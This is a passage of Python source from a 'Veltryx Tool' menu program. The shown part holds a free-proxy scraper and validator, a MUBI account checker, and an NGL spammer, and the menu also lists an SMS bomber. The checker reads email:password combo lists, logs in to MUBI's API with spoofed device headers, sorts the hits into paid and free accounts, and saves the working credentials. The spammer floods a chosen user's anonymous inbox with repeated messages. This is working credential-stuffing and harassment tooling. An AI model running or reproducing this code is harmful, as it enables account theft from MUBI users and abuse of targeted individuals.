                        protocol = "socks5" if proto == "socks5" else "socks4"
                    else:
                        protocol = "http"
                    proxies.append({
                        "ip": match.group("ip"),
                        "port": match.group("port"),
                        "protocol": protocol,
                    })
        return proxies

    def scrape_all_proxies(self, protocol: str, limit: int = 1000) -> List[Dict]:
        scrapers = [
            self.scrape_free_proxy_list,
            self.scrape_sslproxies,
            self.scrape_usproxy,
            self.scrape_proxyscrape_http,
            self.scrape_proxyscrape_socks5,
            self.scrape_proxyscrape_v4_http,          # NEW
            self.scrape_proxyscrape_v4_socks5,        # NEW
            self.scrape_github_gist,
            self.scrape_pubproxy,
            self.scrape_iplocate,
            lambda: self.scrape_geonode(protocol),
        ]
        if protocol == "socks5":
            scrapers.append(self.scrape_socks_proxy_net)

        all_proxies: List[Dict] = []
        with console.status("[bold blue]Scraping proxies from multiple sources...[/bold blue]", spinner="dots"):
            for scraper in scrapers:
                try:
                    proxies = scraper()
                    if proxies:
                        all_proxies.extend(proxies)
                except Exception:
                    pass
                time.sleep(0.2)

        filtered = []
        seen = set()
        for p in all_proxies:
            if p["protocol"] != protocol:
                continue
            key = f"{p['ip']}:{p['port']}"
            if key not in seen:
                seen.add(key)
                filtered.append(p)
        console.print(f"[green]Scraped {len(filtered)} unique {protocol.upper()} proxies.[/green]")
        return filtered

    def validate_single_proxy(self, proxy: Dict, target_url: str, protocol: str) -> Tuple[Dict, bool, float]:
        ip = proxy["ip"]
        try:
            port = int(proxy["port"])
        except (ValueError, TypeError):
            return proxy, False, 0.0

        start = time.perf_counter()
        try:
            if protocol == "http":
                proxies = {
                    "http": f"http://{ip}:{port}",
                    "https": f"http://{ip}:{port}",
                }
            else:
                if not HAS_PYSOCKS:
                    return proxy, False, 0.0
                proxies = {
                    "http": f"socks5://{ip}:{port}",
                    "https": f"socks5://{ip}:{port}",
                }
            resp = requests.get(
                target_url, proxies=proxies, timeout=VALIDATION_TIMEOUT
            )
            if resp.status_code == 200:
                latency = time.perf_counter() - start
                return proxy, True, latency
            else:
                return proxy, False, 0.0
        except Exception:
            return proxy, False, 0.0

    def validate_proxies(self, proxies: List[Dict], protocol: str, target_count: int, target_url: str, workers: int = MAX_WORKERS) -> List[Dict]:
        valid_proxies: List[Dict] = []
        total = len(proxies)
        if total == 0:
            return valid_proxies

        console.print(f"\n[bold blue]Validating {total} proxies with {workers} threads...[/bold blue]")

        progress = Progress(
            SpinnerColumn(),
            TextColumn("[progress.description]{task.description}"),
            BarColumn(),
            TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
            TextColumn("•"),
            TextColumn("[green]Valid: {task.fields[valid]}[/green]"),
            TextColumn("[red]Invalid: {task.fields[invalid]}[/red]"),
            TextColumn("[cyan]Fastest: {task.fields[fastest]:.2f}s[/cyan]"),
            TimeElapsedColumn(),
            console=console,
            transient=False,
        )

        task = progress.add_task(
            "Testing proxies...", total=total, valid=0, invalid=0, fastest=float("inf")
        )

        executor = ThreadPoolExecutor(max_workers=workers)
        futures = {
            executor.submit(self.validate_single_proxy, proxy, target_url, protocol): proxy
            for proxy in proxies
        }

        try:
            for future in as_completed(futures):
                proxy = futures[future]
                try:
                    _, success, latency = future.result()
                except Exception:
                    success, latency = False, 0.0

                if success and latency <= MAX_LATENCY:
                    valid_proxies.append(proxy)
                    if latency < progress.tasks[task].fields["fastest"]:
                        progress.update(task, fastest=latency)
                    progress.update(task, advance=1, valid=len(valid_proxies))
                else:
                    progress.update(task, advance=1, invalid=progress.tasks[task].fields["invalid"] + 1)

                if len(valid_proxies) >= target_count:
                    console.print(f"[yellow]Reached target ({target_count}) – stopping early.[/yellow]")
                    break
        finally:
            executor.shutdown(wait=False, cancel_futures=True)

        progress.stop()
        return valid_proxies[:target_count]

    def generate_random_password(self, length: int = 10) -> str:
        return ''.join(random.choices(string.ascii_letters + string.digits, k=length))

    def save_proxies(self, proxies: List[Dict], filename: str, output_format: int):
        with open(filename, "w", encoding="utf-8") as f:
            for proxy in proxies:
                ip = proxy["ip"]
                port = proxy["port"]
                protocol = proxy.get("protocol", "http")
                user = FIXED_USERNAME
                pwd = self.generate_random_password()
                if output_format == 1:
                    line = f"{ip}:{port}:{user}:{pwd}"
                elif output_format == 2:
                    line = f"{protocol}:{ip}:{port}:{user}:{pwd}"
                elif output_format == 3:
                    line = f"{user}:{pwd}:{ip}:{port}"
                else:
                    line = f"{ip}:{port}"
                f.write(line + "\n")
        console.print(f"[green]Saved {len(proxies)} proxies to [bold]{filename}[/bold][/green]")

    def display_results(self, proxies: List[Dict]):
        if not proxies:
            return
        table = Table(title="Valid Proxies Sample", show_lines=False, box=box.SIMPLE_HEAVY)
        table.add_column("IP", style="cyan", no_wrap=True)
        table.add_column("Port", style="magenta")
        table.add_column("Protocol", style="yellow")
        table.add_column("Latency (s)", style="green")
        for proxy in proxies[:10]:
            table.add_row(proxy["ip"], proxy["port"], proxy.get("protocol", "http"), "—")
        console.print(table)

    def run(self):
        display_tool_banner("Proxy Generator", "Scrape and validate free proxies from multiple sources.")
        if not HAS_BS4:
            console.print("[red]BeautifulSoup4 is required. Install: pip install beautifulsoup4[/red]")
            return

        amount = IntPrompt.ask("[bold cyan]Number of valid proxies needed[/bold cyan]", default=100)
        protocol = Prompt.ask("[bold cyan]Proxy protocol[/bold cyan]", choices=["http", "socks5"], default="http").lower()
        if protocol == "socks5" and not HAS_PYSOCKS:
            console.print("[red]PySocks is required for socks5 validation. Install: pip install pysocks[/red]")
            return
        target_url = Prompt.ask("[bold cyan]Target URL for validation[/bold cyan]", default="http://httpbin.org/ip")
        output = Prompt.ask("[bold cyan]Output filename[/bold cyan]", default="valid_proxies.txt")

        console.print("\n[bold]Output format:[/bold]")
        console.print("1. ip:port:user:pass")
        console.print("2. protocol:ip:port:user:pass")
        console.print("3. user:pass:ip:port")
        console.print("4. ip:port")
        fmt_choice = Prompt.ask("[bold cyan]Choice[/bold cyan]", choices=["1", "2", "3", "4"], default="1")
        fmt = int(fmt_choice)

        scraped = self.scrape_all_proxies(protocol, limit=amount * 5)
        if not scraped:
            console.print("[red]No proxies found. Exiting.[/red]")
            return

        random.shuffle(scraped)

        valid = self.validate_proxies(
            scraped,
            protocol,
            amount,
            target_url,
            workers=MAX_WORKERS,
        )

        if not valid:
            console.print("[red]No valid proxies found. Try again later.[/red]")
            return

        self.save_proxies(valid, output, fmt)
        self.display_results(valid)
        console.print("\n[bold green]✅ Done![/bold green]")

# ==================== MUBI CHECKER ====================
class MUBIChecker:
    def __init__(self):
        self.session = requests.Session()
        self.session.verify = False
        requests.packages.urllib3.disable_warnings()
        
    def generate_guid(self) -> str:
        return str(uuid.uuid4())
    
    def get_headers(self, device_id: str, content_length: int = None) -> Dict:
        headers = {
            'User-Agent': 'okhttp/4.10.0',
            'Pragma': 'no-cache',
            'Accept': 'application/json',
            'Accept-Encoding': 'gzip',
            'Accept-Language': 'fr-FR,fr;q=0.9',
            'Client': 'android',
            'Client-Accept-Audio-Codecs': 'AAC',
            'Client-Accept-Video-Codecs': 'H264',
            'Client-App': 'mubi',
            'Client-Country': 'DZ',
            'Client-Device-Brand': 'OnePlus',
            'Client-Device-Identifier': device_id,
            'Client-Device-Model': 'A5010',
            'Client-Device-OS': '9',
            'Client-Version': '46.0',
            'Connection': 'Keep-Alive',
            'Content-Type': 'application/json; charset=UTF-8',
            'Host': 'api.mubi.com'
        }
        if content_length:
            headers['Content-Length'] = str(content_length)
        return headers
    
    def parse_date(self, date_string: str) -> str:
        if not date_string or date_string == 'Unknown':
            return 'Unknown'
        try:
            if 'T' in date_string:
                dt = datetime.fromisoformat(date_string.replace('Z', '+00:00'))
                return dt.strftime('%Y-%m-%d %H:%M:%S')
            else:
                return date_string
        except:
            return date_string
    
    def extract_plan_info(self, login_data: Dict) -> Tuple[str, str, str]:
        plan = 'Unknown'
        next_renew = 'Unknown'
        status = 'Unknown'
        try:
            user_data = login_data.get('user', {})
            active_subscriber = user_data.get('active_subscriber', False)
            status = 'Paid' if active_subscriber else 'Free'
            if 'current_subscription' in user_data:
                subscription = user_data['current_subscription']
                if 'plan' in subscription and 'name' in subscription['plan']:
                    plan = subscription['plan']['name']
                elif 'plan_name' in subscription:
                    plan = subscription['plan_name']
                if 'renews_at' in subscription and subscription['renews_at']:
                    next_renew = self.parse_date(subscription['renews_at'])
                elif 'ends_at' in subscription and subscription['ends_at']:
                    next_renew = self.parse_date(subscription['ends_at'])
                elif 'current_period_end' in subscription and subscription['current_period_end']:
                    next_renew = self.parse_date(subscription['current_period_end'])
            if 'subscription' in login_data:
                subscription = login_data['subscription']
                if 'plan' in subscription and 'name' in subscription['plan']:
                    plan = subscription['plan']['name']
            response_text = json.dumps(login_data)
            plan_patterns = [
                r'"name":"([^"]+)"[^}]*"type":"subscription',
                r'"plan_name":"([^"]+)"',
                r'"product_name":"([^"]+)"'
            ]
            for pattern in plan_patterns:
                match = re.search(pattern, response_text)
                if match and plan == 'Unknown':
                    plan = match.group(1)
            date_patterns = [
                r'"renews_at":"([^"]+)"',
                r'"ends_at":"([^"]+)"',
                r'"current_period_end":"([^"]+)"',
                r'Next renewal[^"]*"([^"]+)"'
            ]
            for pattern in date_patterns:
                match = re.search(pattern, response_text)
                if match and next_renew == 'Unknown':
                    next_renew = self.parse_date(match.group(1))
            if plan != 'Unknown':
                plan = plan.replace('\\u0026', '&').replace('_', ' ').title()
        except Exception as e:
            logger.warning(f"Warning: Error parsing plan info: {e}")
        return plan, next_renew, status
    
    def check_account(self, email: str, password: str) -> Dict:
        device_id = self.generate_guid()
        try:
            auth_payload = {
                "identifier": email,
                "magic_link": True
            }
            auth_headers = self.get_headers(device_id, len(json.dumps(auth_payload)))
            auth_response = self.session.post(
                "https://api.mubi.com/v3/authentication/login/request",
                json=auth_payload,
                headers=auth_headers,
                timeout=30
            )
            if auth_response.status_code == 404:
                return {'status': 'Failure', 'plan': 'None', 'next_renew': 'None', 'details': 'Account not found (404)', 'email': email, 'password': password}
            if auth_response.status_code != 200:
                return {'status': 'Error', 'plan': 'Unknown', 'next_renew': 'Unknown', 'details': f'Auth failed - HTTP {auth_response.status_code}', 'email': email, 'password': password}
            auth_data = auth_response.json()
            if 'code' in auth_data:
                if auth_data['code'] == 23:
                    return {'status': 'Failure', 'plan': 'None', 'next_renew': 'None', 'details': 'No MUBI account with this email', 'email': email, 'password': password}
            if 'auth_request_token' not in auth_data:
                return {'status': 'Error', 'plan': 'Unknown', 'next_renew': 'Unknown', 'details': 'No authentication token received', 'email': email, 'password': password}
            auth_token = auth_data['auth_request_token']
            login_payload = {
                "auth_request_token": auth_token,
                "identifier": email,
                "password": password
            }
            login_headers = self.get_headers(device_id, len(json.dumps(login_payload)))
            login_response = self.session.post(
                "https://api.mubi.com/v3/authentication/login",
                json=login_payload,
                headers=login_headers,
                timeout=30
            )
            if login_response.status_code != 200:
                error_msg = f'Login failed - HTTP {login_response.status_code}'
                try:
                    error_data = login_response.json()
                    if 'message' in error_data:
                        error_msg = error_data['message']
                except:
                    pass
                return {'status': 'Failure', 'plan': 'None', 'next_renew': 'None', 'details': error_msg, 'email': email, 'password': password}
            login_data = login_response.json()
            if 'code' in login_data and login_data['code'] == 24:
                return {'status': 'Failure', 'plan': 'None', 'next_renew': 'None', 'details': 'Invalid password', 'email': email, 'password': password}
            response_text = login_response.text.lower()
            auth_errors = ["invalid password", "authentication incorrect", "désolé, ce mot de passe n'est pas valide", "sorry, this password is not valid", "incorrect password"]
            if any(error in response_text for error in auth_errors):
                return {'status': 'Failure', 'plan': 'None', 'next_renew': 'None', 'details': 'Invalid password', 'email': email, 'password': password}
            if 'user' not in login_data:
                return {'status': 'Error', 'plan': 'Unknown', 'next_renew': 'Unknown', 'details': 'No user data in response', 'email': email, 'password': password}
            plan, next_renew, status = self.extract_plan_info(login_data)
            user_data = login_data.get('user', {})
            user_id = user_data.get('id', 'Unknown')
            name = user_data.get('name', 'Unknown')
            email_verified = user_data.get('email_verified', False)
            if status == 'Paid':
                final_status = 'Success'
                details = f'PAID Account | User ID: {user_id} | Verified: {email_verified}'
            else:
                final_status = 'FREE'
                details = f'FREE Account | User ID: {user_id} | Verified: {email_verified}'
            details += f' | Created By: @VeltryxDev'
            return {
                'status': final_status,
                'plan': plan,
                'next_renew': next_renew,
                'details': details,
                'email': email,
                'password': password,
                'user_id': user_id,
                'name': name,
                'verified': email_verified
            }
        except requests.exceptions.Timeout:
            return {'status': 'Error', 'plan': 'Unknown', 'next_renew': 'Unknown', 'details': 'Request timeout', 'email': email, 'password': password}
        except requests.exceptions.ConnectionError:
            return {'status': 'Error', 'plan': 'Unknown', 'next_renew': 'Unknown', 'details': 'Connection error - check internet', 'email': email, 'password': password}
        except json.JSONDecodeError as e:
            return {'status': 'Error', 'plan': 'Unknown', 'next_renew': 'Unknown', 'details': f'Invalid JSON response: {str(e)}', 'email': email, 'password': password}
        except Exception as e:
            return {'status': 'Error', 'plan': 'Unknown', 'next_renew': 'Unknown', 'details': f'Unexpected error: {str(e)}', 'email': email, 'password': password}

class MubiCheckerTool:
    def run(self):
        display_tool_banner("Mubi Checker", "Check MUBI accounts from combo file.")
        file_path = Prompt.ask("[prompt_file]Enter combo file path[/prompt_file]").strip().strip("\"'")
        if not os.path.isfile(file_path):
            console.print(Panel(f"[error]❌ ERROR: File '{file_path}' not found![/error]", border_style="red"))
            return

        combos = []
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                line = line.strip()
                if line and ':' in line:
                    parts = line.split(':', 1)
                    email, password = parts[0].strip(), parts[1].strip()
                    if email and password:
                        combos.append((email, password))
        if not combos:
            console.print("[error]No valid combos found in file.[/error]")
            return

        console.print(Panel.fit(f"[info]Loaded {len(combos)} combos. Starting checks...[/info]", border_style="cyan"))
        checker = MUBIChecker()
        results = []
        status_count = {'Success': 0, 'FREE': 0, 'Failure': 0, 'Error': 0}

        with Progress(
            SpinnerColumn(),
            TextColumn("[progress.description]{task.description}"),
            BarColumn(),
            TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
            TimeElapsedColumn(),
            console=console,
            transient=False,
        ) as progress:
            task = progress.add_task("[cyan]Checking accounts...", total=len(combos))
            for idx, (email, password) in enumerate(combos, 1):
                result = checker.check_account(email, password)
                results.append(result)
                status = result['status']
                status_count[status] += 1
                if status == 'Success':
                    console.print(f"[green]✓[/green] {email} -> PAID (Plan: {result['plan']}, Renew: {result['next_renew']})")
                elif status == 'FREE':
                    console.print(f"[yellow]✓[/yellow] {email} -> FREE (Plan: {result['plan']})")
                elif status == 'Failure':
                    console.print(f"[red]✗[/red] {email} -> Failed ({result['details']})")
                else:
                    console.print(f"[red]✗[/red] {email} -> Error ({result['details']})")
                progress.update(task, advance=1)

        summary_table = Table(title="Mubi Checker Results", box=box.SIMPLE_HEAVY, border_style="magenta")
        summary_table.add_column("Status", style="bold cyan")
        summary_table.add_column("Count", style="bold white")
        summary_table.add_row("[green]Paid[/green]", str(status_count.get('Success', 0)))
        summary_table.add_row("[yellow]Free[/yellow]", str(status_count.get('FREE', 0)))
        summary_table.add_row("[red]Failed[/red]", str(status_count.get('Failure', 0)))
        summary_table.add_row("[red]Errors[/red]", str(status_count.get('Error', 0)))
        summary_table.add_row("Total", str(len(combos)))
        console.print(summary_table)

        save_choice = Prompt.ask("[menu_choice]Save results to file? (y/n)[/menu_choice]", choices=["y", "n"], default="n")
        if save_choice == "y":
            default_name = f"mubi_results_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
            output_file = Prompt.ask("[prompt_file]Enter filename[/prompt_file]", default=default_name).strip()
            if not output_file:
                output_file = default_name
            with open(output_file, 'w', encoding='utf-8') as f:
                f.write("MUBI ACCOUNT RESULTS\n")
                f.write("=" * 60 + "\n")
                f.write(f"Generated on: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write("Created By: @VeltryxDev\n")
                f.write("=" * 60 + "\n\n")
                paid = [r for r in results if r['status'] == 'Success']
                if paid:
                    f.write("✓ PAID ACCOUNTS:\n")
                    f.write("-" * 60 + "\n")
                    for r in paid:
                        f.write(f"Email: {r['email']}\nPassword: {r['password']}\nPlan: {r['plan']}\nNext Renew: {r['next_renew']}\nUser ID: {r.get('user_id', 'Unknown')}\nDetails: {r['details']}\n" + "-" * 40 + "\n")
                    f.write("\n")
                free = [r for r in results if r['status'] == 'FREE']
                if free:
                    f.write("® FREE ACCOUNTS:\n")
                    f.write("-" * 60 + "\n")
                    for r in free:
                        f.write(f"Email: {r['email']}\nPassword: {r['password']}\nPlan: {r['plan']}\nUser ID: {r.get('user_id', 'Unknown')}\nDetails: {r['details']}\n" + "-" * 40 + "\n")
                    f.write("\n")
                f.write(" SUMMARY:\n")
                f.write("-" * 60 + "\n")
                f.write(f"Paid Accounts: {status_count.get('Success', 0)}\n")
                f.write(f"Free Accounts: {status_count.get('FREE', 0)}\n")
                f.write(f"Failures: {status_count.get('Failure', 0)}\n")
                f.write(f"Errors: {status_count.get('Error', 0)}\n")
                f.write(f"Total Checked: {len(results)}\n")
            console.print(f"[success]Results saved to {output_file}[/success]")
        else:
            console.print("[info]Results not saved.[/info]")

# ==================== NGL SPAMMER ====================
class NGLSpammer:
    def run(self):
        display_tool_banner("NGL Spammer", "Send anonymous messages to NGL profiles.")
        username = Prompt.ask("[prompt_key]Enter username[/prompt_key]").strip()
        if not username:
            console.print("[error]Username cannot be empty.[/error]")
            return

        question = Prompt.ask("[prompt_key]Enter your message[/prompt_key]").strip()
        if not question:
            console.print("[error]Message cannot be empty.[/error]")
            return

        try:
            quantity = IntPrompt.ask("[prompt_key]Enter quantity (requests to send)[/prompt_key]")
            if quantity <= 0:
                console.print("[error]Quantity must be positive.[/error]")
                return
        except ValueError:
            console.print("[error]Invalid number.[/error]")
            return

        extra = Prompt.ask("[prompt_key]Add more messages? (yes/no)[/prompt_key]", choices=["yes", "no"], default="no").lower()
        additional_message = question
        if extra == "yes":
            additional_message = Prompt.ask("[prompt_key]Enter additional message[/prompt_key]").strip()
            if not additional_message:
                console.print("[warning]No additional message provided, using original message.[/warning]")
                additional_message = question

        url = "https://ngl.link/api/submit"
        session = requests.Session()
        successes = 0
        failures = 0

        with Progress(
            SpinnerColumn(),
            TextColumn("[progress.description]{task.description}"),
            BarColumn(),
            TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
            TimeElapsedColumn(),
            console=console,
            transient=False,
        ) as progress:
            task = progress.add_task("[cyan]Sending messages...", total=quantity)
            for i in range(quantity):
                payload = f"username={username}&question={additional_message}&deviceId=b8803802-3b9a-4f58-81dd-b0483418aecc&gameSlug=&referrer="
                headers = {
                    'authority': 'ngl.link',
                    'accept': '*/*',
                    'accept-language': 'vi,fr-FR;q=0.9,fr;q=0.8,en-US;q=0.7,en;q=0.6',
                    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                    'origin': 'https://ngl.link',
                    'referer': f'https://ngl.link/{username}',
                    'sec-fetch-dest': 'empty',
                    'sec-fetch-mode': 'cors',
                    'sec-fetch-site': 'same-origin',
                    'x-requested-with': 'XMLHttpRequest'
                }
                try:
                    response = session.post(url, headers=headers, data=payload, timeout=10)
                    if response.status_code == 200:
                        successes += 1
                        console.print(f"[green]✓[/green] Sent to {username} | {additional_message}")
                    else:
                        failures += 1
                        console.print(f"[red]✗[/red] Failed to send to {username}. Status: {response.status_code}")
                except Exception as e:
                    failures += 1
                    console.print(f"[red]✗[/red] Error: {e}")
                progress.update(task, advance=1)
                time.sleep(0.1)

        summary_table = Table(title="NGL Spammer Results", box=box.SIMPLE_HEAVY, border_style="cyan")
        summary_table.add_column("Metric", style="bold cyan")
        summary_table.add_column("Value", style="bold white")
        summary_table.add_row("Successes", f"[green]{successes}[/green]")
        summary_table.add_row("Failures", f"[red]{failures}[/red]")
        summary_table.add_row("Total", str(quantity))
        console.print(summary_table)
        console.print("[bold green]✅ Task completed.[/bold green]")

# ==================== MAIN MENU ====================
def main_menu():
    while True:
        display_main_banner()
        options = [
            Panel("[bold cyan][1] Keywords Searcher[/bold cyan]\n[dim]Find lines containing keywords[/dim]",
                  border_style="cyan", box=box.ROUNDED, expand=True),
            Panel("[bold magenta][2] SMS Bomber[/bold magenta]\n[dim]Multi-service SMS campaign[/dim]",
                  border_style="magenta", box=box.ROUNDED, expand=True),
            Panel("[bold green][3] Proxy Generator[/bold green]\n[dim]Scrape and validate proxies[/dim]",
                  border_style="green", box=box.ROUNDED, expand=True),
            Panel("[bold yellow][4] Mubi Checker[/bold yellow]\n[dim]Check MUBI accounts[/dim]",
                  border_style="yellow", box=box.ROUNDED, expand=True),
            Panel("[bold blue][5] NGL Spammer[/bold blue]\n[dim]Send anonymous NGL messages[/dim]",
                  border_style="blue", box=box.ROUNDED, expand=True),
            Panel("[bold red][6] Exit[/bold red]\n[dim]Close the tool[/dim]",
                  border_style="red", box=box.ROUNDED, expand=True),
        ]
        columns = Columns(options, equal=True, expand=True)
        console.print(columns)
        console.print()

        choice = Prompt.ask("[menu_choice]Select an option[/menu_choice]", choices=["1", "2", "3", "4", "5", "6"])
        if choice == "1":
            searcher = KeywordSearcher()
            searcher.run()
            Prompt.ask("[info]Press Enter to return to main menu...[/info]")
        elif choice == "2":
            bomber = SMSBomber()
            bomber.run()
            Prompt.ask("[info]Press Enter to return to main menu...[/info]")
        elif choice == "3":
            proxy_gen = ProxyGenerator()
            proxy_gen.run()
            Prompt.ask("[info]Press Enter to return to main menu...[/info]")
        elif choice == "4":
            mubi_checker = MubiCheckerTool()
            mubi_checker.run()
            Prompt.ask("[info]Press Enter to return to main menu...[/info]")
        elif choice == "5":
            ngl_spammer = NGLSpammer()
            ngl_spammer.run()
            Prompt.ask("[info]Press Enter to return to main menu...[/info]")
        elif choice == "6":
            console.print("[success]👋 Thank you for using Veltryx Tool![/success]")
            sys.exit(0)

if __name__ == "__main__":
    try:
        main_menu()
    except KeyboardInterrupt:
        console.print("\n[warning]Program interrupted. Goodbye![/warning]")
        sys.exit(0)
